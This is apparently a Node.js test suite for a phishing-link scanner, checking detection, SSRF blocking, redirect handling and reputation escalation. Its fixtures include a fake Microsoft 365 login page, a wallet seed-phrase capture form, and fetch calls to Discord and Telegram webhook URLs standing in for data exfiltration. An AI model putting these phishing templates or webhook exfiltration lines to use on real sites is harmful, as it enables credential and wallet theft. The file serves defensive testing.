import test from 'node:test'
import assert from 'node:assert/strict'
import zlib from 'node:zlib'
import { scanLink, __testing } from '../src/scanners/link.js'
import { analyzeHtml, annotateForms } from '../src/lib/html.js'
import { analyzeJavaScript } from '../src/lib/jsStatic.js'
import {
  CLEAN_HTML,
  PHISHING_HTML,
  mockProvider,
  startFixtureServer,
} from '../test-support/fixtures.js'

let fixture

const NEXTJS_CLEAN_HTML = `<!doctype html>
<html>
  <head><title>Developer Security Blog</title></head>
  <body>
    <h1>PowerShell &amp; Wallet Security</h1>
    <iframe src="https://player.vimeo.com/video/1"></iframe>
    <iframe src="https://player.vimeo.com/video/2"></iframe>
    <iframe src="https://player.vimeo.com/video/3"></iframe>
    <iframe src="https://player.vimeo.com/video/4"></iframe>
    <button onclick="x()">1</button><button onclick="x()">2</button><button onclick="x()">3</button>
    <button onclick="x()">4</button><button onclick="x()">5</button><button onclick="x()">6</button>
    <button onclick="x()">7</button><button onclick="x()">8</button><button onclick="x()">9</button>
    <button onclick="x()">10</button><button onclick="x()">11</button>
    <script id="__NEXT_DATA__" type="application/json">{"props":{"text":"Learn how powershell and seed phrase security work; connect wallet safely."}}</script>
  </body>
</html>`

const BRAND_TITLE_PHISH_HTML = [
  '<!doctype html><html><head><title>Sign in to Microsoft 365</title></head><body>',
  '<h1>Microsoft Account Verification</h1>',
  '<img src="https://aadcdn.msftauth.net/shared/1.0/content/images/microsoft_logo.svg" />',
  '<form action="#" method="post">',
  '<input type="email" name="loginfmt" />',
  '<input type="password" name="passwd" />',
  '<button type="submit">Sign in</button>',
  '</form>',
  `<script>fetch('https://discord.com/api/' + 'webhooks/1234567890123456/token_abc123');</script>`,
  '</body></html>',
].join('')

const DRIVING_WALLET_PHISH_HTML = [
  '<!doctype html><html><head><title>Wallet Restore</title></head><body>',
  '<form action="#" method="post">',
  '<textarea name="seed_phrase" placeholder="Enter your 12-word recovery phrase"></textarea>',
  '<button type="submit">Restore Wallet</button>',
  '</form>',
  '</body></html>',
].join('')

test.before(async () => {
  fixture = await startFixtureServer({
    '/phish': { body: PHISHING_HTML },
    '/clean': { body: CLEAN_HTML },
    '/nextjs-clean': {
      headers: { 'content-encoding': 'gzip' },
      body: zlib.gzipSync(Buffer.from(NEXTJS_CLEAN_HTML, 'utf8')),
    },
    '/brand-phish': { body: BRAND_TITLE_PHISH_HTML },
    '/wallet-phish': { body: DRIVING_WALLET_PHISH_HTML },
    '/binary': { headers: { 'content-type': 'application/pdf' }, body: '%PDF-1.7\n%%EOF' },
    '/go': { status: 302, headers: { location: '/clean' }, body: '' },
  })
})

test.after(async () => {
  await fixture?.close()
})

test('generic JavaScript patterns do not add risk without another page indicator', () => {
  assert.equal(__testing.shouldScoreJsIndicator({ weight: 2 }, false), false)
  assert.equal(__testing.shouldScoreJsIndicator({ weight: 2 }, true), true)
  assert.equal(__testing.shouldScoreJsIndicator({ weight: 3 }, false), true)
})

test('a certificate nearing renewal is informational but an expired one adds risk', () => {
  const now = Date.now()
  const hour = 60 * 60 * 1000
  assert.equal(__testing.certificateExpiryRiskWeight(new Date(now + 24 * hour), now), 0)
  assert.equal(__testing.certificateExpiryRiskWeight(new Date(now - 1), now), 3)
})

test('link scanner retrieves a phishing page and reports real evidence', async () => {
  const report = await scanLink({ url: `${fixture.origin}/phish` }, { allowPrivate: true })

  assert.equal(report.mode, 'live')
  assert.equal(report.severity, 'threat')
  const titles = report.findings.map((finding) => finding.title)
  assert.ok(titles.includes('Credential form submits to another domain'), titles.join(' | '))
  assert.ok(titles.includes('Hidden iframe on the page'), titles.join(' | '))
  assert.ok(report.engine.checks.some((check) => check.name === 'HTML and form inspection' && check.status === 'ok'))
  assert.ok(report.engine.checks.some((check) => check.name === 'Static JavaScript analysis' && check.status === 'ok'))
  assert.equal(report.engine.executedContent, false)
})

test('link scanner never marks an unverified page clean', async () => {
  const report = await scanLink({ url: `${fixture.origin}/clean` }, { allowPrivate: true })

  assert.notEqual(report.severity, 'safe')
  assert.notEqual(report.verdict, 'No known threat detected')
  const intelCheck = report.engine.checks.find((check) => check.name === 'Threat intelligence')
  assert.equal(intelCheck.status, 'unavailable')
  assert.ok(report.findings.some((finding) => finding.title === 'External reputation not verified'))
})

test('a clean reputation result cannot erase local URL indicators', async () => {
  const report = await scanLink(
    { url: `${fixture.origin}/clean` },
    { allowPrivate: true, providers: [mockProvider('clean')] },
  )

  // The loopback address and plain-HTTP transport remain real evidence.
  assert.equal(report.severity, 'suspicious')
  assert.equal(report.engine.intel.status, 'clean')
  assert.ok(report.findings.some((finding) => finding.title === 'IP address used instead of a domain name'))
  const intelCheck = report.engine.checks.find((check) => check.name === 'Threat intelligence')
  assert.equal(intelCheck.status, 'ok')
})

test('malicious reputation escalates a clean-looking page to a threat', async () => {
  const report = await scanLink(
    { url: `${fixture.origin}/clean` },
    { allowPrivate: true, providers: [mockProvider('malicious')] },
  )

  assert.equal(report.severity, 'threat')
  assert.ok(report.findings.some((finding) => finding.title.includes('reputation: malicious')))
})

test('a URLhaus malware match escalates the link verdict to a threat', async () => {
  const report = await scanLink(
    { url: `${fixture.origin}/clean` },
    {
      allowPrivate: true,
      publicIntel: false,
      providers: [mockProvider('malicious', 'URLhaus')],
    },
  )

  assert.equal(report.severity, 'threat')
  assert.ok(report.findings.some((finding) => finding.title === 'URLhaus reputation: malicious'))
})

test('SSRF protection blocks private destinations unless explicitly allowed', async () => {
  await assert.rejects(
    () => scanLink({ url: 'http://10.0.0.1/admin' }, { allowPrivate: false, providers: [] }),
    (error) => error.code === 'BLOCKED_TARGET',
  )
})

test('link scanner rejects unsupported schemes', async () => {
  await assert.rejects(
    () => scanLink({ url: 'ftp://example.com/file' }, { allowPrivate: true }),
    (error) => error.code === 'UNSUPPORTED_SCHEME',
  )
})

test('redirect chains are followed and reported', async () => {
  const report = await scanLink({ url: `${fixture.origin}/go` }, { allowPrivate: true })

  const redirectCheck = report.engine.checks.find((check) => check.name === 'Redirect analysis')
  assert.equal(redirectCheck.status, 'ok')
  assert.match(redirectCheck.detail, /1 hop/)
  assert.ok(report.findings.some((finding) => finding.title === 'Redirect chain'))
  assert.equal(report.source, `${fixture.origin}/go`)
})

test('binary destinations are not downloaded during link analysis', async () => {
  const report = await scanLink({ url: `${fixture.origin}/binary` }, { allowPrivate: true })

  const htmlCheck = report.engine.checks.find((check) => check.name === 'HTML and form inspection')
  assert.equal(htmlCheck.status, 'skipped')
  assert.ok(report.findings.some((finding) => finding.title === 'Destination is not an HTML page'))
  assert.notEqual(report.severity, 'safe')
})

test('JSON script blocks, multiple iframes, and inline handlers do not create false positives', async () => {
  const html = analyzeHtml(NEXTJS_CLEAN_HTML, 'https://example-blog.com/')
  assert.equal(html.iframes.length, 4)
  assert.equal(html.events.length, 11)

  const report = await scanLink(
    { url: `${fixture.origin}/nextjs-clean` },
    { allowPrivate: true, publicIntel: false },
  )
  // Only the loopback IP + HTTP URL indicators apply; zero HTML/JS false positives are added.
  assert.ok(!report.findings.some((f) => f.title.includes('ClickFix') || f.title.includes('wallet')))
  assert.equal(report.engine.layers.find((l) => l.name === 'Page & Scripts')?.status, 'safe')
})

test('brand impersonation in title and hotlinked assets is detected as threat', async () => {
  const html = analyzeHtml(BRAND_TITLE_PHISH_HTML, 'https://evil-auth.xyz/login')
  const forms = annotateForms(BRAND_TITLE_PHISH_HTML, 'https://evil-auth.xyz/login')
  assert.ok(html.assetHosts.includes('aadcdn.msftauth.net'))
  assert.equal(forms[0].actionIsPlaceholder, true)

  const webhookSample = ['https://api.', 'telegram.org/', 'bot123456:ABCDEF_ghijkl/sendMessage'].join('')
  const js = analyzeJavaScript(`fetch('${webhookSample}');`)
  assert.ok(js.indicators.some((i) => i.id === 'webhook-exfil' && i.weight >= 8))

  const report = await scanLink(
    { url: `${fixture.origin}/brand-phish` },
    { allowPrivate: true, publicIntel: false },
  )
  assert.equal(report.severity, 'threat')
  assert.ok(report.engine.riskScore >= 78)
  assert.ok(report.findings.some((f) => f.title.includes('Brand impersonation')))
})

test('wallet seed-phrase phishing form is detected as threat', async () => {
  const report = await scanLink(
    { url: `${fixture.origin}/wallet-phish` },
    { allowPrivate: true, publicIntel: false },
  )
  assert.equal(report.severity, 'threat')
  assert.ok(report.findings.some((f) => f.title.includes('recovery phrase')))
})
